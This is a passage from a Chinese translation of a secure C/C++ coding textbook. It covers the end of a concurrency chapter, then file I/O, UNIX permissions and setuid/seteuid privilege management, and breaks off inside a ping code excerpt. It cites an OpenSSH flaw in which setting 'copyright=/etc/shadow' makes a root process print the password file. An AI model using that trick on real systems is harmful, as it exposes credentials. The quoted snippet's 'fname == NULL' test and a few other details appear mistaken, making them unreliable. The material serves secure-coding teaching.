- 1. 检查时间到使用时间（TOCTTOU；也称为检查时间、使用时间或 TOCTOU）漏洞，其中访问控制检查与它们保护的操作不是原子的，允许攻击者违反访问控制规则。

- 2. 审计时间到使用时间（TOATTOU）漏洞，由于非原子性，审计轨迹与实际访问不一致，违反了准确性要求。这允许攻击者掩盖活动，避免入侵检测软件（IDS）触发。

- 3. 替换时间到使用时间（TORTTOU）漏洞，仅存在于包装器中，攻击者在包装器替换系统调用参数但内核访问它们之前修改这些参数，违反了安全策略。

### 7.8. 总结

并发已经存在了几十年。在很长一段时间里，普遍认为并发是下一个大趋势，我们很快都将实现并发程序。并发已被应用于并发收益超过其成本的应用领域。然而，有两个因素阻碍了并发程序的更广泛采用。首先，对于绝大多数程序员来说，开发并发程序既困难又容易出错。其次，处理器速度呈指数级增长，在不需要并发的情况下就提供了性能改进。直到 2005 年，CPU 时钟频率一直在持续提高，仅此一点就足以提高在这些 CPU 上运行的所有应用程序的性能。

越来越多的证据表明，单 CPU 性能稳步提升的时代已经结束。自 2005 年以来，时钟频率一直保持不变。相反，处理器制造商一直在增加每个芯片上的执行单元（核心）数量。因此，单线程应用程序的性能在很大程度上停滞不前，因为额外的核心对这类应用程序几乎没有或没有优势。单个应用程序高效利用可用 CPU 核心的唯一方式是通过并行性。这一趋势给应用程序开发和编程语言开发社区带来压力，要求它们有效地支持并发。因此，C 和 C++ 标准的 2011 年新版本将线程支持集成到各自的语言中。编译器供应商已开始实现和交付这些功能。这些编译器的初始版本在支持并行性方面比较保守，以支持现有代码库。然而，行业似乎正处于通过并发执行和工具实现变更来提升性能的一系列起伏和停滞的边缘，在此期间，代码库需要现代化才能正确且安全地运行。

不幸的是，对于绝大多数程序员来说，开发并发系统仍然困难且容易出错；我们仍然缺乏能够实现并发广泛采用的编程模型。可能 C++ 中的 lambda 表达式是个例外，C 和 C++ 标准采用的多线程方法在很大程度上与开发者多年来苦苦挣扎却未成功的相同方法。应用程序开发和编程语言开发社区非常清楚这个问题，并提出了许多解决方案，例如 Cilk、Intel Threading Building Blocks、OpenMP、QtConcurrent 等等。对这些不同方法的经验有限。到目前为止，似乎没有一种成本效益高的解决方案能解决程序员难以推理并发的根本问题。

那么，当采用并发的压力增加与开发人员无法进行并发编程相遇时会发生什么呢？轻描淡写地说，会出现一片混乱。在未来几年中，并发很可能成为大量漏洞的根源，因为我们正努力发现哪些方法会成功，哪些方法会被抛在一边。





## 第 8 章 文件 I/O

与 David Riley 和 David Svoboda 合著

1. David Riley 是威斯康星大学拉克罗斯分校的计算机科学教授。David Svoboda 是 SEI CERT 的技术人员。

> 但是，当我来时，—在她醒来前片刻，—这里过早地躺着高贵的巴黎和真实的罗密欧，已死去。
>
> —威廉·莎士比亚，《罗密欧与朱丽叶》，第五幕第三场

C 和 C++ 程序在其正常操作中通常会读取和写入文件。许多漏洞源于这些程序与文件系统交互时的不规则性——文件系统的操作由底层操作系统定义。最常见的是，这些漏洞源于文件识别问题、权限管理不当和竞争条件。本章将讨论这些主题中的每一个。

### 8.1. 文件 I/O 基础

安全地执行文件 I/O 可能是一项艰巨的任务，部分原因在于接口、操作系统和文件系统存在很大差异。例如，C 和 POSIX 标准除了定义特定于实现的接口外，还定义了用于执行文件 I/O 的单独接口。Linux、Windows 和 Mac OS X 都有其特殊之处。最重要的是，每个操作系统都有多种文件系统可用。由于企业中存在异构系统，每个操作系统都支持多种文件系统。

#### 文件系统

许多 UNIX 和类 UNIX 操作系统使用 UNIX 文件系统（UFS）。一些专有 UNIX 系统的供应商，例如 SunOS/Solaris、System V Release 4、HP-UX 和 Tru64 UNIX，已采用 UFS。其中大多数将 UFS 调整为自己的用途，添加了其他供应商的 UNIX 版本可能无法识别的专有扩展。

说到文件系统，Linux 被称为操作系统中的“瑞士军刀”[Jones 2007]。Linux 支持多种文件系统，包括较旧的文件系统，如 MINIX、MS-DOS 和 ext2。Linux 还支持较新的日志文件系统，如 ext4、日志文件系统（JFS）和 ReiserFS。此外，Linux 支持加密文件系统（CFS）和虚拟文件系统 /proc。

Mac OS X 开箱即用地支持多种不同的文件系统，包括 Mac OS 分层文件系统扩展格式（HFS+）、BSD 标准文件系统格式（UFS）、网络文件系统（NFS）、ISO 9660（用于 CD-ROM）、MS-DOS、SMB（服务器消息块 [Windows 文件共享标准]）、AFP（AppleTalk 文件协议 [Mac OS 文件共享]）和 UDF（通用磁盘格式）。

其中许多文件系统，例如 NFS、AFS（Andrew 文件系统）和 Open Group DFS（分布式文件系统），都是分布式文件系统，允许用户访问存储在异构计算机上的共享文件，就像这些文件存储在用户自己的硬盘上一样。

C 和 C++ 标准都未定义目录或分层文件系统的概念。POSIX [ISO/IEC/IEEE 9945:2009] 规定：

> 系统中的文件按层次结构组织，其中所有非终端节点都是目录，所有终端节点都是任何其他类型的文件。

分层文件系统很常见，尽管平面文件系统也存在。在分层文件系统中，文件按层次树状结构组织，具有一个不被任何其他目录包含的单一根目录；所有非叶节点都是目录，所有叶节点都是其他（非目录）文件类型。由于多个目录项可能引用同一文件，该层次结构恰当地描述为有向无环图（DAG）。

文件由一组块组成（通常位于磁盘上）。在 UFS 中，每个文件都有一个关联的固定长度记录，称为 i-节点，它维护文件的所有属性并保存固定数量块的地址。图 8.1 显示了一个示例 i-节点。i-节点中的最后一个地址保留用于指向另一块地址的指针。

![](img/306ff08bf9633cc820247ee762b7c9da_248_0.png)

图 8.1. 示例 i-节点

目录是由目录项列表组成的特殊文件。目录项包括目录中的文件名和关联的 i-节点编号。

文件有名称。文件命名约定各不相同，但由于 MS-DOS，8.3 文件命名约定得到广泛支持。通常，路径名用于代替文件名。路径名包括文件或目录的名称，还包括导航文件系统以定位文件的信息。绝对路径名以文件分隔符字符开头，这意味着路径名中第一个文件名的前身是进程的根目录。在 MS-DOS 和 Windows 系统上，此分隔符字符前也可以带有驱动器号，例如 c:。如果路径名不以文件分隔符字符开头，则称为相对路径名，路径名中第一个文件名的前身是进程的当前工作目录。多个路径名可能解析为同一文件。

2. 通常，POSIX 系统上为正斜杠 "/"，Windows 系统上为反斜杠 "\\"。

图 8.2 显示了路径名的组成部分。路径名以正斜杠开头，表明它是绝对路径名。路径中的非终端名称引用目录，终端文件名可能引用目录或常规文件。

![](img/306ff08bf9633cc820247ee762b7c9da_248_1.png)

图 8.2. 路径名组件

#### 特殊文件

我们在本节介绍中提到过，目录是特殊文件。特殊文件包括目录、符号链接、命名管道、套接字和设备文件。

目录仅包含其他文件的列表（目录的内容）。使用 ls -l 命令查看时，它们的权限字段首字母标记为 d：

```
drwxr-xr-x /
```

目录之所以这样命名，是因为贝尔实验室参与了 Multics 项目。显然，当开发人员试图决定如何称呼可以在其中查找文件名以获取文件信息的东西时，电话目录的类比浮现在脑海中。

*符号链接* 是对其他文件的引用。此类引用存储为文件路径的文本表示形式。权限字符串中用 `l` 表示符号链接：

```
lrwxrwxrwx termcap -> /usr/share/misc/termcap
```

*命名管道* 使不同进程能够通信，可以存在于文件系统的任何位置。命名管道使用命令 `mkfifo` 创建，例如 `mkfifo mypipe`。权限字符串的首字母用 `p` 表示：

```
prw-rw--- mypipe
```

*套接字* 允许运行在同一台机器上的两个进程之间进行通信。权限字符串的首字母用 `s` 表示：

```
srwxrwxrwx X0
```

*设备文件* 用于应用访问权限，并将对文件的操作定向到相应的设备驱动程序。字符设备仅提供串行输入或输出流（权限字符串的首字母用 `c` 表示）：

```
crw------- /dev/kbd
```

*块设备* 是随机可访问的（用 `b` 表示）：

```
brw-rw--- /dev/hda
```

### 8.2. 文件 I/O 接口

C 中的文件 I/O 包含 `<stdio.h>` 定义的所有函数。I/O 操作的安全性取决于特定的编译器实现、操作系统和文件系统。旧版库通常比新版本更容易受到安全缺陷的影响。

字节或 char 类型字符用于有限字符集中的字符数据。字节输入函数将输入读入字节字符和字节字符串：`fgetc()`、`fgets()`、`getc()`、`getchar()`、`fscanf()`、`scanf()`、`vfscanf()` 和 `vscanf()`。

字节输出函数从字节字符和字节字符串执行输出：`fputc()`、`fputs()`、`putc()`、`putchar()`、`fprintf()`、`fprintf()`、`vfprintf()` 和 `vprintf()`。

字节输入/输出函数是 `ungetc()` 函数、字节输入函数和字节输出函数的并集。

宽字符或 `wchar_t` 类型字符用于自然语言字符数据。

宽字符输入函数将输入读入宽字符和宽字符串：`fgetwc()`、`fgetws()`、`getwc()`、`getwchar()`、`fwscanf()`、`wscanf()`、`vfwscanf()` 和 `vwscanf()`。

宽字符输出函数从宽字符和宽字符串执行输出：`fputwc()`、`fputws()`、`putwc()`、`putwchar()`、`fwprintf()`、`wprintf()`、`vfwprintf()` 和 `vwprintf()`。

宽字符输入/输出函数是 `ungetwc()` 函数、宽字符输入函数和宽字符输出函数的并集。由于宽字符输入/输出函数较新，其设计相对于相应的字节输入/输出函数进行了一些改进。

#### 数据流

输入和输出映射到逻辑数据流，其属性比其所连接的实际物理设备（如终端和结构化存储设备上支持的文件）更加统一。

通过打开文件，流与外部文件关联，这可能涉及创建新文件。创建现有文件会导致其先前内容被丢弃。如果调用者不仔细限制可以打开哪些文件，这可能导致现有文件被意外覆盖，或者更糟的是，攻击者利用此漏洞在易受攻击的系统上销毁文件。

通过 `<stdio.h>` 提供的 `FILE` 机制访问的文件称为*流文件*。

程序启动时，预定义了三个文本流，无需显式打开：

- `stdin`：标准输入（用于读取常规输入）
- `stdout`：标准输出（用于写入常规输出）
- `stderr`：标准错误（用于写入诊断输出）

文本流 `stdin`、`stdout` 和 `stderr` 是指向 `FILE` 类型的指针的表达式。初次打开时，标准错误流不是完全缓冲的。如果流不是交互式设备，标准输入和标准输出流是完全缓冲的。





## 打开和关闭文件

fopen() 函数打开由文件名指向的字符串命名的文件，并将一个流与其关联。该函数具有以下签名：

点击此处查看代码图像

```
1 FILE *fopen(
2     const char * restrict filename,
3     const char * restrict mode
4 );
```

参数 mode 指向一个字符串。如果字符串有效，则以指示的模式打开文件；否则，行为未定义。

### C99 支持以下模式：

- r: 以读取方式打开文本文件
- w: 截断为零长度或创建文本文件以供写入
- a: 追加；打开或创建文本文件以在文件末尾写入
- rb: 以读取方式打开二进制文件
- wb: 截断为零长度或创建二进制文件以供写入
- ab: 追加；打开或创建二进制文件以在文件末尾写入
- r+: 以更新方式（读取和写入）打开文本文件
- w+: 截断为零长度或创建文本文件以供更新
- a+: 追加；打开或创建文本文件以供更新，在文件末尾写入
- r+b 或 rb+: 以更新方式（读取和写入）打开二进制文件
- w+b 或 wb+: 截断为零长度或创建二进制文件以供更新
- a+b 或 ab+: 追加；打开或创建二进制文件以供更新，在文件末尾写入

CERT 提出，WG14 接受，为 C11 添加了一种独占模式。使用独占模式（mode 参数中 x 作为最后一个字符）打开文件时，如果文件已存在或无法创建，则操作失败。否则，文件将以独占（也称为非共享）访问方式创建，具体程度取决于底层系统对独占访问的支持。

- wx: 创建独占文本文件以供写入
- wbx: 创建独占二进制文件以供写入
- wxc: 创建独占文本文件以供更新
- w+bx 或 wx+b: 创建独占二进制文件以供更新

添加此模式解决了本章后面将描述的一个重要安全漏洞，该漏洞涉及竞争条件。

可以通过调用 fclose() 函数关闭文件，使文件与控制流解除关联。流的任何未写入的缓冲数据都会传递给主机环境以写入文件。任何未读取的缓冲数据都会被丢弃。

关联文件关闭后（包括标准文本流），指向 FILE 对象的指针的值是不确定的。引用不确定的值是未定义行为。

零长度文件（未由输出流写入任何字符）是否实际存在是由实现定义的。

已关闭的文件可能随后由同一程序或另一程序执行重新打开，其内容可被重新获取或修改。如果 main() 函数返回到其原始调用者，或调用了 exit() 函数，则在程序终止前会关闭所有打开的文件（并刷新所有输出流）。其他程序终止路径，例如调用 abort() 函数，可能不会正确关闭所有文件。因此，尚未写入磁盘的缓冲数据可能会丢失。Linux 保证即使在程序异常终止时也会刷新这些数据。

## POSIX

除了支持标准 C I/O 函数外，POSIX 还定义了一些自己的函数。这些函数包括用于打开和关闭文件的函数，具有以下签名：

点击此处查看代码图像

```
int open(const char *path, int oflag, ...);
int close(int fildes);
```

`open()` 函数不操作 `FILE` 对象，而是创建一个引用文件的 *打开的文件描述* 和一个引用该打开的文件描述的 *文件描述符*。其他 I/O 函数（如 `close()`）使用文件描述符来引用该文件。

文件描述符是每个进程独有的非负整数，用于标识打开的文件以进行文件访问。文件描述符的值范围是 0 到 `OPEN_MAX`。一个进程同时打开的文件描述符不得超过 `OPEN_MAX` 个。一种常见的攻击是耗尽可用文件描述符的数量，以发起拒绝服务（DoS）攻击。

打开的文件描述是进程或一组进程访问文件的记录。文件描述符只是一个标识符或句柄；它实际上不描述任何内容。打开的文件描述包括文件的文件偏移量、文件状态和文件访问模式。图 8.3 显示了两个分别打开同一文件或 i-node 的独立进程示例。存储在打开的文件描述中的信息对每个进程都不同，而存储在 i-node 中的信息与文件关联，对每个进程都相同。

![](img/306ff08bf9633cc820247ee762b7c9da_251_0.png)

在 POSIX 系统上，流通常包含一个文件描述符。可以调用 POSIX `fileno()` 来获取与流关联的文件描述符。反之，可以调用 `fdopen()` 函数将流与文件描述符关联。表 8.1 总结了 `fopen()` 和 `open()` 函数之间的区别。

| fopen() | open() |
|---|---|
| 由 C 标准指定 | 由 POSIX 指定 |
| 返回 `FILE` * I/O 流 | 返回 `int`（文件描述符） |
| 通过字符串指定模式 | 通过位掩码指定模式 |
| 通常调用 `open()` | 系统调用 |
| 使用 `fclose()` 关闭 | 使用 `close()` 关闭 |

## C++ 中的文件 I/O

C++ 提供了与 C 相同的系统调用和语义，只有语法不同。C++ `<iostream>` 库包含 `<cstdio>`，它是 `<stdio.h>` 的 C++ 版本。因此，C++ 支持所有 C I/O 函数调用以及 `<iostream>` 对象。

在 C++ 中，不要使用 `FILE` 来处理文件流，而应使用 `ifstream` 处理基于文件的输入流，使用 `ofstream` 处理基于文件的输出流，使用 `fstream` 处理同时处理输入和输出的文件流。所有这些类都继承自 `fstream` 并对字符（字节）进行操作。

对于宽字符 I/O，使用 `wchar_t`，应使用 `wifstream`、`wofstream` 和 `wfstream`。

C++ 提供了以下用于对字符（字节）进行操作的流：

- cin 用于标准输入，替代 stdin
- cout 用于标准输出；替代 stdout
- cerr 用于无缓冲标准错误；替代 stderr
- clog 用于带缓冲的标准错误；有用于日志记录

对于宽字符流，使用 wcin、wcout、wcerr 和 wclog。

示例 8.1 是一个简单的 C++ 程序，它从名为 test.txt 的文件读取字符数据并将其写入标准输出。

### 示例 8.1. 在 C++ 中读取和写入字符数据

点击此处查看代码图像

```
01 #include <iostream>
02 #include <fstream>
03
04 using namespace std;
05
06 int main(void) {
07   ifstream infile;
08   infile.open("test.txt", ifstream::in);
09   char c;
10   while (infile >> c)
11     cout << c;
12   infile.close();
13
14   return 0;
}
```

### 8.3. 访问控制

涉及文件系统和文件 I/O 的大多数攻击都涉及攻击者对其缺乏足够权限的文件执行操作。不同的文件系统有不同的访问控制模型。

UFS 和 NFS 均使用 UNIX 文件权限模型。这绝不是唯一的访问控制模型。例如，AFS 和 DFS 使用访问控制列表（ACL）。本章的目的是描述一个访问控制模型示例，以便为讨论文件系统漏洞和攻击建立上下文。因此，本章仅介绍 UNIX 文件权限模型。

权限和特权这两个术语含义相似但略有不同，尤其是在 UNIX 文件权限模型的上下文中。特权是对计算机系统的权力授予。因此，特权属于用户或用户代理或替代者（例如 UNIX 进程）。权限是访问资源所需的特权，因此与资源（例如文件）相关联。

特权模型往往是系统特定且复杂的。它们经常呈现出“完美风暴”，因为管理特权和权限的错误通常会直接导致安全漏洞。

UNIX 设计基于诸如 Multics 之类的大型多用户分时系统的理念。³ UNIX 中访问控制模型的基本目标是防止用户和程序恶意（或意外）修改其他用户的数据或操作系统数据。这种设计对于限制安全妥协可能造成的损害也很有用。但是，用户仍然需要一种安全的方式来完成安全敏感的任务。

UNIX 与 Multics 的关系是多方面的，尤其是在安全方面，这尤其具有讽刺意味。UNIX 拒绝了 Multics 的广泛保护模型。

UNIX 系统的用户具有用户名，该用户名与用户 ID（UID）相关联。将用户名映射到 UID 所需的信息维护在 /etc/passwd 中。超级 UID（root）的 UID 为 0，可以访问任何文件。每个用户都属于一个组，通常具有组 ID（GID）。用户还可以属于补充组。

用户通过提供用户名和密码来向 UNIX 系统进行身份验证。登录程序检查 /etc/passwd 或影子文件 /etc/shadow，以确定用户名是否对应于该系统上的有效用户，以及提供的密码是否对应于与该 UID 关联的密码。

### UNIX 文件权限

UNIX 文件系统中的每个文件都有一个所有者（UID）和一个组（GID）。所有权决定哪些用户和进程可以访问文件。只有文件所有者或 root 可以更改权限。此特权不能委托或共享。权限是



- Read: 读取文件或列出目录内容
- Write: 写入文件或目录
- Execute: 执行文件或递归目录树

这些权限可以授予或撤销给以下每一类用户：

- User: 文件的所有者
- Group: 文件所属组的成员用户
- Others: 既不是文件所有者也不是所属组成员的用户

文件权限通常由一组八进制值表示，如图 8.4 所示。在此示例中，所有者被授予读、写和执行权限；文件所属组的成员用户和其他用户被授予读和执行权限。

文件权限 755

| 用户 | 组 | 其他 |
| :---: | :---: | :---: |
| 1 1 1 | 1 0 1 | 1 0 1 |

图 8.4. 由八进制值向量表示的文件权限

查看文件权限的另一种方法是在 UNIX 上使用 ls -l 命令：

点击此处查看代码图像

```
drwx------  2 usr1  cert  512 Aug 20  2003 risk management
lrwxrwxrwx  1 usr1  cert    15 Apr  7 09:11 risk.m -> risk mgmnt
-rw-r--r--  1 usr1  cert  1754 Mar  8 18:11 words05.ps
-r-sr-xr-x  1 root  bin   9176 Apr  6  2012 /usr/bin/rs
-r-sr-sr-x  1 root  sys   2196 Apr  6  2012 /usr/bin/passwd
```

权限字符串中的第一个字符指示文件类型：普通文件 -、目录 d、符号链接 l、设备 b/c、套接字 s 或 FIFO f/p。例如，risk management 权限字符串中的 d 表示该文件是一个目录。权限字符串中的其余字符指示分配给用户、组和其他用户的权限。这些权限可以是 r（读）、w（写）、x（执行）、s（设置 ID）或 t（粘滞位）。例如，文件 words05.ps 为所有者分配了读和写权限，为组和其他用户分配了只读权限。

访问文件时，进程的有效用户 ID（EUID）会与文件所有者 UID 进行比较。如果用户不是所有者，则比较 GID，然后再测试其他用户。

受限删除标志或粘滞位由 POSIX <sys/stat.h> 头文件中定义的符号常量 S_ISVTX 表示。如果目录可写且目录上设置了 S_ISVTX 模式位，则只有文件所有者、目录所有者和 root 可以重命名或删除目录中的文件。如果目录上未设置 S_ISVTX 模式位，则拥有目录写权限的用户可以重命名或删除文件，即使该用户不是所有者。粘滞位通常设置在共享目录上，例如 /tmp。如果在非目录文件上设置了 S_ISVTX 模式位，则行为未指定。

最初，粘滞位仅对可执行文件有意义。它表示程序运行时应被锁定在物理内存中，而不交换到磁盘。这也是它被称为“sticky”的原因。虚拟内存系统最终在确定哪些页面应驻留在物理内存方面变得比人类更聪明。在同一时期，安全需求建议了该位在目录上的当前用途。

文件还具有执行时设置用户 ID 位，由符号常量 S_ISUID 表示。该位可以设置在可执行进程映像文件上，表示进程以文件所有者的特权运行（即，新进程的 EUID 和保存的设置用户 ID 设置为文件所有者 ID），而不是用户的特权。

执行时设置组 ID 位（S_ISGID）类似。它设置在可执行进程映像文件上，表示进程以文件所属组所有者的特权运行（即，新进程的有效组 ID 和保存的设置组 ID 设置为文件所属组 GID），而不是用户所在组的特权。

## 进程特权

上一节介绍了几种不同的进程用户 ID，但未对其进行解释。其中第一种是实际用户 ID（RUID）。RUID 是启动进程的用户的 ID，除非被更改，否则与父进程的用户 ID 相同。有效用户 ID（EUID）是内核检查权限时实际使用的 ID，因此决定了进程的权限。如果新进程映像文件的设置用户 ID 模式位被设置，则新进程映像的 EUID 设置为新进程映像文件的用户 ID。最后，保存的设置用户 ID（SSUID）是针对执行时设置用户 ID 程序的进程映像文件所有者的 ID。

除了进程用户 ID 之外，进程还有与进程用户 ID 大致平行的进程组 ID。进程具有实际组 ID（RGID），即调用进程的用户的主组 ID。进程还具有有效组 ID（EGID），它是内核检查权限时使用的 GID 之一。EGID 与补充组 ID 结合使用。保存的设置组 ID（SSGID）是针对执行时设置组 ID 程序的进程映像文件所有者的 GID。每个进程都维护一个名为 *补充组 ID* 的组列表，进程是这些组的成员。当内核检查组权限时，此列表与 EGID 一起使用。

由 C 标准 `system()` 调用或由 POSIX `fork()` 和 `exec()` 系统调用实例化的进程，会从父进程继承其 RUID、RGID、EUID、EGID 和补充组 ID。

在图 8.5 所示的示例中，文件由 UID 25 拥有一个 RUID 为 25 的进程执行存储在文件 `program` 中的进程映像。程序文件由 UID 18 拥有。但是，当程序执行时，它以父进程的权限执行。因此，程序以 RUID 和 EUID 为 25 运行，并能够访问由该 UID 拥有的文件。

![](img/306ff08bf9633cc820247ee762b7c9da_254_0.png)

图 8.5. 执行非 setuid 程序

在图 8.6 所示的示例中，运行 RUID 为 25 的进程可以读写由该用户拥有的文件。该进程执行存储在由 UID 18 拥有的文件 `program` 中的进程映像，但文件上设置了执行时设置用户 ID 位。该进程现在以 RUID 为 25 但 EUID 为 18 运行。结果，程序可以访问由 UID 18 拥有的文件，但不能访问由 UID 25 拥有的文件，除非将 EUID 设置为实际 UID。

![](img/306ff08bf9633cc820247ee762b7c9da_254_1.png)

图 8.6. 执行 setuid 程序

保存的设置用户 ID 功能允许程序恢复上次 exec() 调用时建立的 EUID。否则，程序可能需要以 root 身份运行才能执行相同的功能。同样，保存的设置组 ID 功能允许程序恢复上次 exec() 调用时建立的有效组 ID。

要永久放弃特权，请在调用 exec() 之前将 EUID 设置为 RUID，以便不将提升的特权传递给新程序。

### 更改特权

最小特权原则指出，系统中的每个程序和每个用户都应使用完成工作所需的最小特权集进行操作 [Saltzer 1974, 1975]。这是一种经过时间考验的明智策略，用于缓解漏洞。如果包含漏洞的进程不比攻击者更特权，那么利用该漏洞也几乎无法获益。

如果您的进程以提升的特权运行并访问共享目录或用户目录中的文件，那么您的程序可能会被利用来对用户的程序没有适当权限的文件执行操作。暂时或永久放弃提升的特权，允许程序以与非特权用户相同的限制访问文件。可以通过将 EUID 设置为 RUID 来暂时撤销提升的特权，这利用了操作系统的底层特权模型，防止用户执行其没有权限执行的任何操作。但是，这种方法在依赖不同访问控制机制（例如 AFS）的文件系统上，仍可能导致不安全的程序。

在 FreeBSD 4.4（及更早版本）中分发的 OpenSSH 版本中发生了一个特权提升漏洞。此版本的 OpenSSH 以 root 特权运行，但在打开文件之前并不总是放弃特权：

点击此处查看代码图像

```
1   fname = login_getcapstr(lc, "copyright", NULL,NULL);
2   if (fname == NULL && (f=fopen(fname,"r")) != NULL) {
3       while (fgets(buf, sizeof(buf), f) != NULL)
4           fputs(buf, stdout);
5       fclose(f);
6   }
```

此漏洞允许攻击者通过在用户的 /.login_conf 文件中指定以下配置选项来读取文件系统中的任何文件：

```
copyright=/etc/shadow
```

为了消除此类漏洞，具有提升特权的进程可能需要承担普通用户的特权，无论是永久性还是暂时性。暂时放弃特权在以与非特权用户相同的限制访问文件时很有用，但对于限制允许执行任意代码的漏洞（例如缓冲区溢出）的影响则没那么有用，因为提升的特权可以恢复。

没有提升特权的进程可能需要在实际用户 ID 和保存的设置用户 ID 之间切换。

虽然放弃特权是一种有效的缓解策略，但它并不能完全消除一开始就以提升特权运行的风险。特权管理函数复杂且存在微妙的可移植性差异。未能理解其行为可能导致特权提升漏洞。

### 特权管理函数

一般来说，进程可以将其 EUID 更改为其 RUID（启动程序的用户）和保存的设置用户 ID，这允许进程切换有效特权。具有 root 特权的进程当然可以做任何事情。

C 标准未定义特权管理 API。POSIX seteuid()、setuid() 和 setreuid() 函数以及非标准 setresuid() 函数都可用于操作进程 UID。这些函数在不同版本的 UNIX 上具有不同的语义，可能导致可移植应用程序出现安全问题。但是，对于 login 和 su 等实用程序来说，它们是必需的，这些实用程序必须将 UID 永久更改为新值，通常是非特权用户的值。

seteuid() 函数更改与进程关联的 EUID，并具有以下签名：

```
int seteuid(uid_t euid);
```

非特权用户进程只能将 EUID 设置为 RUID 或 SUID。以 root 特权运行的进程可以将 EUID 设置为任何值。setegid() 函数对组的行为相同。

假设名为 admin 的用户具有 UID 1000，并运行一个由 bin 用户（UID = 1）拥有且文件上设置了执行时设置用户 ID 位的文件。例如，假设一个程序最初具有以下 UID：



RUID 1000 admin
EUID 1 bin
SSUID 1 bin

要暂时放弃特权，它可以调用 seteuid(1000)：

RUID 1000 admin
EUID 1000 admin
SSUID 1 bin

要恢复特权，它可以调用 seteuid(1)：

RUID 1000 admin
EUID 1 bin
SSUID 1 bin

setuid() 函数会更改与进程关联的 EUID：

```
int setuid(uid_t uid);
```

setuid() 函数主要用于永久性地承担某个用户的角色，通常是为了放弃特权。安装了 set-user-ID-on-execution 位且需要使用 RUID 执行操作的应用程序需要它。例如，lpr 需要提升的 EUID 来执行特权操作，但作业应使用用户的实际 RUID 进行打印。

当调用者拥有适当权限时，setuid() 会设置调用进程的 RUID、EUID 和保存的 set-user-ID。当调用者没有适当权限时，setuid() 仅设置 EUID。

那么，“适当权限”究竟是什么意思？在 Solaris 上，它意味着 EUID 为 0（即进程以 root 身份运行）。在 Linux 上，它意味着进程拥有 CAP_SETUID 能力，且 EUID 必须是集合 {0, RUID, SSUID} 的成员。在 BSD 上，所有用户始终拥有“适当权限”。

图 8.7 展示了一个描述 Linux 上 setuid() 实现的有限状态自动机（FSA）。

![](img/306ff08bf9633cc820247ee762b7c9da_256_0.png)

图 8.7. 描述 Linux 2.4.18 中 setuid 的 FSA（来源：[Chen 2002]）

setuid() 的行为各不相同，反映了不同历史实现的行为。因此，Solaris 8 和 FreeBSD 4.4 对 setuid() 有不同但同样复杂的图。相比之下，setuid() 的图相当简单。出于这些原因，应尽可能使用 seteuid() 而不是 setuid()。

setresuid() 函数用于显式设置 RUID、EUID 和 SSUID：

单击此处查看代码图像

```
int setresuid(
uid_t ruid, uid_t euid, uid_t suid
);
```

setresuid() 函数会设置所有三个 UID，成功时返回 0，发生错误时返回 -1。如果 ruid、euid 或 suid 参数中的任何一个为 -1，则当前进程的相应 RUID、EUID 或 SSUID 保持不变。超级用户可以将 ID 设置为任何他们喜欢的值。非特权用户可以将任何 ID 设置为三个当前 ID 中的任何一个值。

setreuid() 函数将当前进程的 RUID 和 EUID 设置为 ruid 和 euid 参数指定的值：

```
int setreuid(uid_t ruid, uid_t euid);
```

如果 ruid 或 euid 参数中的任何一个为 -1，则当前进程的相应有效或实际用户 ID 保持不变。拥有“适当权限”的进程可以将任一 ID 设置为任何值。非特权进程只有在 euid 参数等于进程的 RUID、EUID 或 SSUID 时，才能设置 EUID。未明确规定没有适当权限的进程是否被允许将 RUID 更改为与当前实际、有效或保存的 set-user-ID 匹配。

如果可能，应优先使用 setresuid() 或 seteuid() 函数。setresuid() 函数在所有 POSIX 特权管理函数中具有最清晰的语义，并在所有支持它的系统上以相同方式实现（Linux、FreeBSD、HP-UX 以及 OpenBSD 3.3 及更高版本）。不幸的是，它在 Solaris 上不受支持。它还具有最清晰的语义，即显式将所有三个 UID 设置为指定值；从不只设置一两个，总是不设置或全设置；并且只要 EUID = 0 或每个 UID 匹配三个先前 UID 值中的任何一个，它就始终有效。

seteuid() 函数仅设置 EUID。它比 setresuid() 可用于更多平台，包括 Linux、BSD 和 Solaris。其语义几乎与 setresuid() 一样清晰：它设置 EUID 且从不影响 RUID 或 SSUID，并且只要 EUID = 0 就始终有效。但是，如果 EUID 不是 0，则它在 Linux 和 Solaris 上仅在新 EUID 匹配三个旧 UID 中的任何一个时有效，在 BSD 上仅在新 EUID 匹配旧 RUID 或 SSUID 时有效。

## 管理特权

在继续之前，在此停下来回顾一下是个不错的时机，同时也要澄清一些术语，因为当有人说某个程序是“setuid 程序”或“setgid 程序”时，理解其含义可能会令人困惑。setuid 程序是指设置了 set-user-ID 执行位的程序。同样，setgid 程序是指设置了 set-group-ID 执行位的程序。并非所有调用 setuid() 或 setgid() 的程序都是 setuid 或 setgid 程序。setuid 程序可以以 root 身份运行（set-user-ID-root），也可以使用更受限的特权运行。

非 root suid 和 setgid 程序通常用于执行有限或特定的任务。这些程序仅限于将 EUID 更改为 RUID 和 SSUID。在可能的情况下，系统应采用这种方法进行设计，而不是创建 set-user-ID-root 程序。

setgid 程序的一个好例子是 wall 程序，它通过向每个用户的终端设备写入消息，向系统上的所有用户广播消息。普通（非 root）用户无法直接写入另一个用户的终端设备，因为这将允许用户互相监视或干扰对方的终端会话。wall 程序可以以受控且安全的方式执行此功能。

wall 程序安装为 setgid tty，并以 tty 组成员身份运行：

```
-r-xr-sr-x 1 root tty [...] /usr/bin/wall
```

wall 程序操作的终端设备被设置为组可写：

```
crw--w---- 1 usr1 tty 5, 5 [...] /dev/ttyp5
```

这种设计允许 wall 程序代表非特权用户写入这些设备，但防止非特权用户执行其他可能允许攻击者攻破系统的非特权操作。

set-user-ID-root 程序用于更复杂的特权任务。passwd 程序由用户运行以更改该用户的密码。它需要打开一个特权文件并进行受控更改，而不允许用户修改同一文件中存储的其他用户的密码。因此，passwd 程序被定义为 set-user-ID-root 程序：

单击此处查看代码图像

```
$ ls -l /usr/bin/passwd
-r-sr-sr-x 1 root bin [...] /usr/bin/passwd
```

ping 程序是一种计算机网络管理实用程序，用于测试 Internet 协议（IP）网络上主机的可达性，并测量从源主机发送到目标计算机的消息的往返时间。ping 程序也是一个 set-user-ID-root 程序：

单击此处查看代码图像

```
$ ls -l /sbin/ping
-r-sr-xr-x 1 root bin [...] /sbin/ping
```

这是必要的，因为 ping 程序的实现需要使用原始套接字。幸运的是，这个程序做了“正确的事”，在不再需要提升的特权时会放弃它们，如示例 8.2 所示。

### 示例 8.2. ping 程序片段

单击此处查看代码图像

```
01 setlocale(LC_ALL, "");
02
03 icmp_sock = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
04 socket_errno = errno;
05
06 uid = getuid();
07 if (setuid(uid)) {
08 perror("ping: setuid");
